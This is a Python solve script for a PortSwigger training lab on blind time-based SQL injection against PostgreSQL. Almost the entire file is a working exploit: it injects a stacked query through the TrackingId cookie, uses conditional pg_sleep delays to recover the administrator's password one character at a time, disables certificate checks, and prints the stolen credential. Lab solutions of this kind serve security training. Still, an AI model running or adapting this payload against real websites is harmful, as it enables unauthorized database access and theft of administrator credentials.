#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with time delays and information retrieval.
PostgreSQL — uses pg_sleep conditional delay to extract administrator password.
"""

import argparse
import re
import string
import time
import requests
import urllib3

urllib3.disable_warnings()

CHARSET = string.ascii_lowercase + string.digits
DELAY = 5
THRESHOLD = 4


def inject(lab_host: str, tracking_id: str, char: str, pos: int) -> bool:
    payload = (
        f"{tracking_id}'; SELECT CASE WHEN (SUBSTRING(password,{pos},1)='{char}') "
        f"THEN pg_sleep({DELAY}) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--"
    )
    start = time.time()
    requests.get(
        f"https://{lab_host}/",
        headers={"Cookie": f"TrackingId={payload}"},
        verify=False,
        timeout=20,
    )
    return (time.time() - start) >= THRESHOLD


def get_tracking_id(lab_host: str) -> str:
    resp = requests.get(f"https://{lab_host}/", verify=False)
    match = re.search(r'TrackingId=([^;]+)', resp.headers.get("Set-Cookie", ""))
    return match.group(1) if match else "x"


def extract_password(lab_host: str, tracking_id: str) -> str:
    password = ""
    for pos in range(1, 21):
        for char in CHARSET:
            if inject(lab_host, tracking_id, char, pos):
                password += char
                print(f"\r[*] Password so far: {password}", end="", flush=True)
                break
    print()
    return password


def main():
    parser = argparse.ArgumentParser(description="Blind SQLi time delays (PostgreSQL) — extract admin password")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--tracking-id", help="TrackingId cookie value (auto-detected if omitted)")
    args = parser.parse_args()

    tid = args.tracking_id or get_tracking_id(args.lab_host)
    print(f"[*] TrackingId: {tid}")
    print("[*] Extracting password via time delays (slow — ~5s per character)...")

    password = extract_password(args.lab_host, tid)
    print(f"[+] Administrator password: {password}")


if __name__ == "__main__":
    main()
